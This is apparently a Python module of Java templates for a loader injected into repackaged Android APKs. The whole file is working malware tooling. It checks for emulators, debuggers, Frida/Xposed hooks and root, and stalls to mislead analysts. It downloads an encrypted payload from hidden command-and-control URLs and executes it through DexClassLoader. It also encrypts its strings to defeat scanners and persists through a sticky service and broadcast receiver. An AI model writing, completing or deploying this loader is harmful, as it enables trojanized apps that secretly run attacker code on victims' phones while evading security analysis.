"""Java source for the injected loader.

Every class here is compiled with javac, run through R8, and dropped into the
target APK as an extra dex. Nothing in this file touches the payload: the
loader's only job is to decide whether it is being watched, obtain the sealed
blob, open it, and hand the bytes to a DexClassLoader.

Templates use string.Template ($name) because Java is full of braces.
"""

from __future__ import annotations

from string import Template

# Indices into the encrypted string table. Changing this order without
# changing the table builder in loader.py breaks every lookup silently.
S_THREAD = 0
S_CACHE_DIR = 1
S_DEX_NAME = 2
S_PAYLOAD_CLASS = 3
S_PAYLOAD_METHOD = 4
S_ASSET = 5
S_USER_AGENT = 6
S_GUARD = 7
S_URLS = 8
S_PINS = 9
STRING_COUNT = 10

# Internal loader class names. A randomized public class must never collide
# with one of these, or javac silently overwrites the file.
RESERVED_CLASS_NAMES = frozenset(
    {"Core", "Streams", "Local", "Crypt", "S", "Guard", "Net", "Entry"}
)

# Java keywords and literals that cannot name a type.
JAVA_RESERVED_WORDS = frozenset(
    """abstract assert boolean break byte case catch char class const continue
    default do double else enum extends final finally float for goto if
    implements import instanceof int interface long native new package private
    protected public return short static strictfp super switch synchronized
    this throw throws transient try void volatile while true false null""".split()
)


ENTRY_JAVA = Template(
    """\
package $package;

import android.content.Context;

public final class $entry {

    public static void start(Context context) {
        try {
            Core.launch(context);
        } catch (Throwable ignored) {
        }
    }
}
"""
)


CORE_JAVA = Template(
    """\
package $package;

import android.content.Context;
import dalvik.system.DexClassLoader;
import java.io.File;
import java.io.FileOutputStream;
import java.lang.reflect.Method;
import java.util.concurrent.atomic.AtomicBoolean;

final class Core {

    private static final AtomicBoolean ARMED = new AtomicBoolean(false);

    private Core() {
    }

    static void launch(Context context) {
        if (!ARMED.compareAndSet(false, true)) {
            return;
        }
        Context app = context.getApplicationContext();
        final Context ctx = app != null ? app : context;
        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                try {
                    cycle(ctx);
                } catch (Throwable ignored) {
                }
            }
        }, S.text(ctx, $s_thread));
        worker.setDaemon(true);
        worker.start();
    }

    private static void cycle(Context ctx) throws Exception {
        int verdict = Guard.verdict(ctx);
        if (verdict != 0) {
            if (Guard.POLICY_ABORT) {
                return;
            }
            if (Guard.POLICY_DELAY) {
                Guard.stall(verdict);
            }
        }

        byte[] blob = Net.pull(ctx);
        if (blob == null) {
            blob = Local.asset(ctx);
        }
        if (blob == null) {
            return;
        }

        byte[] dex = Crypt.open(ctx, blob);
        if (dex == null || dex.length < 8) {
            return;
        }

        File dir = new File(ctx.getCodeCacheDir(), S.text(ctx, $s_cache_dir));
        if (!dir.isDirectory() && !dir.mkdirs()) {
            return;
        }
        File target = new File(dir, S.text(ctx, $s_dex_name));
        FileOutputStream out = new FileOutputStream(target);
        try {
            out.write(dex);
            out.flush();
        } finally {
            Streams.close(out);
        }

        DexClassLoader loader = new DexClassLoader(
                target.getAbsolutePath(),
                dir.getAbsolutePath(),
                null,
                Core.class.getClassLoader());
        Class<?> stage = loader.loadClass(S.text(ctx, $s_payload_class));
        Method enter = stage.getMethod(S.text(ctx, $s_payload_method), Context.class);
        enter.invoke(null, ctx);
    }
}
"""
)


STREAMS_JAVA = Template(
    """\
package $package;

import java.io.ByteArrayOutputStream;
import java.io.Closeable;
import java.io.IOException;
import java.io.InputStream;

final class Streams {

    private Streams() {
    }

    static byte[] drain(InputStream in) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        byte[] buffer = new byte[8192];
        int read;
        while ((read = in.read(buffer)) > 0) {
            out.write(buffer, 0, read);
        }
        return out.toByteArray();
    }

    static void close(Closeable target) {
        if (target == null) {
            return;
        }
        try {
            target.close();
        } catch (Throwable ignored) {
        }
    }
}
"""
)


LOCAL_JAVA = Template(
    """\
package $package;

import android.content.Context;
import java.io.InputStream;

final class Local {

    private Local() {
    }

    static byte[] asset(Context ctx) {
        InputStream in = null;
        try {
            in = ctx.getAssets().open(S.text(ctx, $s_asset));
            return Streams.drain(in);
        } catch (Throwable ignored) {
            return null;
        } finally {
            Streams.close(in);
        }
    }
}
"""
)


CRYPT_JAVA = Template(
    """\
package $package;

import android.content.Context;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

final class Crypt {

    private static final int SALT = 16;
    private static final int ITER = 4;
    private static final int IV = 12;
    private static final int TAG = 16;
    private static final int KEY = 32;

    // The key is split across two arrays and mixed with the package name.
    // Neither array alone is the key, and the reassembly is bound to the
    // application it was built for.
    private static final int[] A = {$masked};
    private static final int[] B = {$mask};

    private static byte[] cache;

    private Crypt() {
    }

    static byte[] key(Context ctx) {
        if (cache != null) {
            return cache;
        }
        synchronized (Crypt.class) {
            if (cache != null) {
                return cache;
            }
            String pkg = ctx.getPackageName();
            if (pkg == null || pkg.length() == 0) {
                pkg = " ";
            }
            byte[] out = new byte[KEY];
            for (int i = 0; i < KEY; i++) {
                out[i] = (byte) (A[i] ^ B[i] ^ (pkg.charAt(i % pkg.length()) & 0xFF));
            }
            cache = out;
            return cache;
        }
    }

    static byte[] open(Context ctx, byte[] blob) {
        if (blob == null || blob.length < SALT + ITER + IV + TAG) {
            return null;
        }
        try {
            byte[] iv = new byte[IV];
            System.arraycopy(blob, SALT + ITER, iv, 0, IV);
            int offset = SALT + ITER + IV;
            Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
            cipher.init(
                    Cipher.DECRYPT_MODE,
                    new SecretKeySpec(key(ctx), "AES"),
                    new GCMParameterSpec(128, iv));
            return cipher.doFinal(blob, offset, blob.length - offset);
        } catch (Throwable ignored) {
            return null;
        }
    }
}
"""
)


STRING_TABLE_JAVA = Template(
    """\
package $package;

import android.content.Context;

final class S {

    // Every literal the loader needs, sealed with the same key as the payload.
    // The array is ciphertext: `strings` on this dex yields nothing useful.
    private static final String[] T = {$table};

    private S() {
    }

    static String text(Context ctx, int index) {
        if (index < 0 || index >= T.length) {
            return "";
        }
        byte[] plain = Crypt.open(ctx, hex(T[index]));
        if (plain == null) {
            return "";
        }
        try {
            return new String(plain, "UTF-8");
        } catch (Throwable ignored) {
            return "";
        }
    }

    private static byte[] hex(String value) {
        int length = value.length() / 2;
        byte[] out = new byte[length];
        for (int i = 0; i < length; i++) {
            out[i] = (byte) Integer.parseInt(value.substring(i * 2, i * 2 + 2), 16);
        }
        return out;
    }
}
"""
)


# Every literal the sandbox checks compare against, in the order Guard.java
# indexes them. These are the needles a scanner greps for -- "frida",
# "xposed", "goldfish" -- so they ship sealed with the payload key and are
# split back out at runtime.
GUARD_STRINGS: tuple[tuple[str, str], ...] = (
    ("MAPS_PATH", "/proc/self/maps"),
    ("STATUS_PATH", "/proc/self/status"),
    ("TRACER", "TracerPid:"),
    ("LOOPBACK", "127.0.0.1"),
    ("HOOK_FRIDA", "frida"),
    ("HOOK_GUM", "gum-js-loop"),
    ("HOOK_GMAIN", "gmain"),
    ("HOOK_LINJECT", "linjector"),
    ("HOOK_XPOSED", "xposed"),
    ("HOOK_SUBSTRATE", "substrate"),
    ("HOOK_MAGISK", "magisk"),
    ("FP_GENERIC", "generic"),
    ("FP_UNKNOWN", "unknown"),
    ("MDL_GOOGLE", "google_sdk"),
    ("MDL_EMULATOR", "Emulator"),
    ("MDL_SDK_BUILT", "Android SDK built for"),
    ("HW_GOLDFISH", "goldfish"),
    ("HW_RANCHU", "ranchu"),
    ("HW_VBOX", "vbox86"),
    ("PRD_SDK", "sdk"),
    ("PRD_GOOGLE", "google_sdk"),
    ("PRD_VBOX", "vbox86p"),
    ("PRD_EMULATOR", "emulator"),
    ("MFR_GENYMOTION", "Genymotion"),
    ("TAGS_TESTKEYS", "test-keys"),
    ("QEMU_PIPE", "/dev/qemu_pipe"),
    ("QEMU_SOCKET", "/dev/socket/qemud"),
    ("QEMU_LIB", "/system/lib/libc_malloc_debug_qemu.so"),
    ("QEMU_TRACE", "/sys/qemu_trace"),
    ("SUPERUSER_APK", "/system/app/Superuser.apk"),
    ("SU_SBIN", "/sbin/su"),
    ("SU_SYSTEM_BIN", "/system/bin/su"),
    ("SU_SYSTEM_XBIN", "/system/xbin/su"),
    ("SU_LOCAL_XBIN", "/data/local/xbin/su"),
    ("SU_LOCAL_BIN", "/data/local/bin/su"),
    ("SU_SD_XBIN", "/system/sd/xbin/su"),
    ("SU_FAILSAFE", "/system/bin/failsafe/su"),
    ("SU_LOCAL", "/data/local/su"),
    ("SU_SUBIN", "/su/bin/su"),
    ("SU_DAEMONSU", "/system/xbin/daemonsu"),
)


GUARD_JAVA = Template(
    """\
package $package;

import android.content.Context;
import android.os.Build;
import android.os.Debug;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileReader;
import java.net.InetSocketAddress;
import java.net.Socket;

final class Guard {

    static final boolean POLICY_ABORT = $abort;
    static final boolean POLICY_DELAY = $delay;

    private static final int MASK = $checks;
    private static final long WAIT_MS = $wait_ms;
    private static final long JITTER_MS = $jitter_ms;

$guard_consts

    private static String[] cached;

    private Guard() {
    }

    // Every needle this class compares against arrives sealed, in one blob,
    // and is split back out here. The dex carries no readable "frida".
    private static String[] lex(Context ctx) {
        if (cached != null) {
            return cached;
        }
        String blob = S.text(ctx, $s_guard);
        cached = blob.length() == 0 ? new String[0] : blob.split("\\n");
        return cached;
    }

    static int verdict(Context ctx) {
        String[] g = lex(ctx);
        if (g.length < $guard_count) {
            return 0;
        }
        int flags = 0;
        try {
            if ((MASK & 1) != 0 && emulator(g)) {
                flags |= 1;
            }
        } catch (Throwable ignored) {
        }
        try {
            if ((MASK & 2) != 0 && watched(g)) {
                flags |= 2;
            }
        } catch (Throwable ignored) {
        }
        try {
            if ((MASK & 4) != 0 && hooked(g)) {
                flags |= 4;
            }
        } catch (Throwable ignored) {
        }
        try {
            if ((MASK & 8) != 0 && rooted(g)) {
                flags |= 8;
            }
        } catch (Throwable ignored) {
        }
        return flags;
    }

    // A payload that quits the moment it sees an emulator announces itself.
    // Stalling makes the sample look dead while the analyst watches it.
    static void stall(int flags) {
        long total = WAIT_MS;
        if (JITTER_MS > 0) {
            total += (long) (Math.random() * JITTER_MS);
        }
        long deadline = System.currentTimeMillis() + total;
        while (true) {
            long left = deadline - System.currentTimeMillis();
            if (left <= 0) {
                return;
            }
            try {
                Thread.sleep(Math.min(left, 60000L));
            } catch (InterruptedException stop) {
                return;
            }
        }
    }

    private static boolean emulator(String[] g) {
        String fingerprint = safe(Build.FINGERPRINT);
        String model = safe(Build.MODEL);
        String product = safe(Build.PRODUCT);
        String hardware = safe(Build.HARDWARE);
        String brand = safe(Build.BRAND);
        String device = safe(Build.DEVICE);
        String manufacturer = safe(Build.MANUFACTURER);
        String tags = safe(Build.TAGS);

        if (fingerprint.startsWith(g[$FP_GENERIC]) || fingerprint.startsWith(g[$FP_UNKNOWN])) {
            return true;
        }
        if (model.contains(g[$MDL_GOOGLE])
                || model.contains(g[$MDL_EMULATOR])
                || model.contains(g[$MDL_SDK_BUILT])) {
            return true;
        }
        if (hardware.contains(g[$HW_GOLDFISH])
                || hardware.contains(g[$HW_RANCHU])
                || hardware.contains(g[$HW_VBOX])) {
            return true;
        }
        if (product.contains(g[$PRD_SDK])
                || product.contains(g[$PRD_GOOGLE])
                || product.contains(g[$PRD_VBOX])
                || product.contains(g[$PRD_EMULATOR])) {
            return true;
        }
        if (brand.startsWith(g[$FP_GENERIC]) && device.startsWith(g[$FP_GENERIC])) {
            return true;
        }
        if (manufacturer.contains(g[$MFR_GENYMOTION]) || brand.contains(g[$MFR_GENYMOTION])) {
            return true;
        }
        if (tags.contains(g[$TAGS_TESTKEYS])) {
            return true;
        }
        if (new File(g[$QEMU_PIPE]).exists()
                || new File(g[$QEMU_SOCKET]).exists()
                || new File(g[$QEMU_LIB]).exists()
                || new File(g[$QEMU_TRACE]).exists()) {
            return true;
        }
        return false;
    }

    private static boolean watched(String[] g) {
        if (Debug.isDebuggerConnected() || Debug.waitingForDebugger()) {
            return true;
        }
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new FileReader(g[$STATUS_PATH]));
            String line;
            while ((line = reader.readLine()) != null) {
                if (line.startsWith(g[$TRACER])) {
                    String value = line.substring(g[$TRACER].length()).trim();
                    if (value.length() > 0 && Integer.parseInt(value) != 0) {
                        return true;
                    }
                }
            }
        } catch (Throwable ignored) {
        } finally {
            Streams.close(reader);
        }
        return false;
    }

    private static boolean hooked(String[] g) {
        String maps = slurp(g[$MAPS_PATH]);
        if (maps != null) {
            String lowered = maps.toLowerCase();
            if (lowered.contains(g[$HOOK_FRIDA])
                    || lowered.contains(g[$HOOK_GUM])
                    || lowered.contains(g[$HOOK_GMAIN])
                    || lowered.contains(g[$HOOK_LINJECT])
                    || lowered.contains(g[$HOOK_XPOSED])
                    || lowered.contains(g[$HOOK_SUBSTRATE])
                    || lowered.contains(g[$HOOK_MAGISK])) {
                return true;
            }
        }
        Socket probe = new Socket();
        try {
            probe.connect(new InetSocketAddress(g[$LOOPBACK], 27042), 120);
            return true;
        } catch (Throwable ignored) {
            return false;
        } finally {
            Streams.close(probe);
        }
    }

    private static boolean rooted(String[] g) {
        for (int i = $su_first; i <= $su_last; i++) {
            if (new File(g[i]).exists()) {
                return true;
            }
        }
        return false;
    }

    private static String slurp(String path) {
        BufferedReader reader = null;
        try {
            reader = new BufferedReader(new FileReader(path));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line).append('\\n');
            }
            return sb.toString();
        } catch (Throwable ignored) {
            return null;
        } finally {
            Streams.close(reader);
        }
    }

    private static String safe(String value) {
        return value == null ? "" : value;
    }
}
"""
)


NET_JAVA = Template(
    """\
package $package;

import android.content.Context;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.security.KeyStore;
import java.security.MessageDigest;
import java.security.cert.CertificateException;
import java.security.cert.X509Certificate;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManager;
import javax.net.ssl.TrustManagerFactory;
import javax.net.ssl.X509TrustManager;

final class Net {

    private static final int TIMEOUT_MS = $timeout;
    private static final int ATTEMPTS = $retries;

    private Net() {
    }

    // The delivery URLs and certificate pins are sealed like everything else.
    // A plaintext C2 hostname in a dex is the first thing any scanner reads.
    private static String[] split(Context ctx, int index, int exactLength) {
        String blob = S.text(ctx, index);
        if (blob.length() == 0) {
            return new String[0];
        }
        String[] parts = blob.split("\\n");
        int count = 0;
        for (int i = 0; i < parts.length; i++) {
            if (accept(parts[i], exactLength)) {
                count++;
            }
        }
        String[] out = new String[count];
        int next = 0;
        for (int i = 0; i < parts.length; i++) {
            if (accept(parts[i], exactLength)) {
                out[next++] = parts[i];
            }
        }
        return out;
    }

    private static boolean accept(String value, int exactLength) {
        if (value == null || value.length() == 0) {
            return false;
        }
        if (exactLength > 0) {
            return value.length() == exactLength;
        }
        return value.startsWith("http");
    }

    static byte[] pull(Context ctx) {
        String[] targets = split(ctx, $s_urls, 0);
        if (targets.length == 0) {
            return null;
        }
        String[] pins = split(ctx, $s_pins, 64);
        for (int attempt = 0; attempt < ATTEMPTS; attempt++) {
            for (int i = 0; i < targets.length; i++) {
                byte[] got = fetch(ctx, targets[i], pins);
                if (got != null && got.length > 0) {
                    return got;
                }
            }
            if (attempt + 1 < ATTEMPTS) {
                try {
                    long backoff = 1500L * (attempt + 1) + (long) (Math.random() * 2000);
                    Thread.sleep(backoff);
                } catch (InterruptedException stop) {
                    return null;
                }
            }
        }
        return null;
    }

    private static byte[] fetch(Context ctx, String address, String[] pins) {
        HttpURLConnection conn = null;
        InputStream in = null;
        try {
            URL url = new URL(address);
            conn = (HttpURLConnection) url.openConnection();
            conn.setConnectTimeout(TIMEOUT_MS);
            conn.setReadTimeout(TIMEOUT_MS);
            conn.setInstanceFollowRedirects(true);
            conn.setRequestProperty("User-Agent", S.text(ctx, $s_user_agent));
            conn.setRequestProperty("Accept", "*/*");
            if (conn instanceof HttpsURLConnection && pins.length > 0) {
                ((HttpsURLConnection) conn).setSSLSocketFactory(pinned(pins));
            }
            if (conn.getResponseCode() != 200) {
                return null;
            }
            in = conn.getInputStream();
            return Streams.drain(in);
        } catch (Throwable ignored) {
            return null;
        } finally {
            Streams.close(in);
            if (conn != null) {
                conn.disconnect();
            }
        }
    }

    private static SSLSocketFactory pinned(final String[] pins) throws Exception {
        final X509TrustManager base = platformTrust();
        X509TrustManager checking = new X509TrustManager() {
            @Override
            public void checkClientTrusted(X509Certificate[] chain, String authType)
                    throws CertificateException {
                base.checkClientTrusted(chain, authType);
            }

            @Override
            public void checkServerTrusted(X509Certificate[] chain, String authType)
                    throws CertificateException {
                base.checkServerTrusted(chain, authType);
                if (chain == null || chain.length == 0) {
                    throw new CertificateException("empty chain");
                }
                String leaf = digest(chain[0].getEncoded());
                if (leaf == null) {
                    throw new CertificateException("cannot digest leaf certificate");
                }
                for (int i = 0; i < pins.length; i++) {
                    if (pins[i].equalsIgnoreCase(leaf)) {
                        return;
                    }
                }
                throw new CertificateException("certificate pin mismatch");
            }

            @Override
            public X509Certificate[] getAcceptedIssuers() {
                return base.getAcceptedIssuers();
            }
        };
        SSLContext context = SSLContext.getInstance("TLS");
        context.init(null, new TrustManager[] {checking}, new java.security.SecureRandom());
        return context.getSocketFactory();
    }

    private static X509TrustManager platformTrust() throws Exception {
        TrustManagerFactory factory =
                TrustManagerFactory.getInstance(TrustManagerFactory.getDefaultAlgorithm());
        factory.init((KeyStore) null);
        TrustManager[] managers = factory.getTrustManagers();
        for (int i = 0; i < managers.length; i++) {
            if (managers[i] instanceof X509TrustManager) {
                return (X509TrustManager) managers[i];
            }
        }
        throw new CertificateException("no platform trust manager");
    }

    private static String digest(byte[] data) {
        try {
            MessageDigest sha = MessageDigest.getInstance("SHA-256");
            byte[] out = sha.digest(data);
            StringBuilder sb = new StringBuilder(out.length * 2);
            for (int i = 0; i < out.length; i++) {
                sb.append(Character.forDigit((out[i] >> 4) & 0xF, 16));
                sb.append(Character.forDigit(out[i] & 0xF, 16));
            }
            return sb.toString();
        } catch (Throwable ignored) {
            return null;
        }
    }
}
"""
)


SERVICE_JAVA = Template(
    """\
package $package;

import android.app.Service;
import android.content.Intent;
import android.os.IBinder;

public final class $service extends Service {

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            $entry.start(this);
        } catch (Throwable ignored) {
        }
        return START_STICKY;
    }
}
"""
)


RECEIVER_JAVA = Template(
    """\
package $package;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public final class $receiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            $entry.start(context);
        } catch (Throwable ignored) {
        }
    }
}
"""
)


def render(template: Template, **values: object) -> str:
    return template.substitute(**values)


PROGUARD_RULES = Template(
    """\
-keep,allowobfuscation class $entry_fqn {
    public static void start(android.content.Context);
}
-keep,allowobfuscation class $service_fqn {
    <init>();
}
-keep,allowobfuscation class $receiver_fqn {
    <init>();
}
-keepclassmembers class $service_fqn {
    public android.os.IBinder onBind(android.content.Intent);
    public int onStartCommand(android.content.Intent, int, int);
}
-keepclassmembers class $receiver_fqn {
    public void onReceive(android.content.Context, android.content.Intent);
}
-keepattributes *Annotation*
-dontwarn **
-repackageclasses '$r8_package'
-printmapping $mapping_path
"""
)
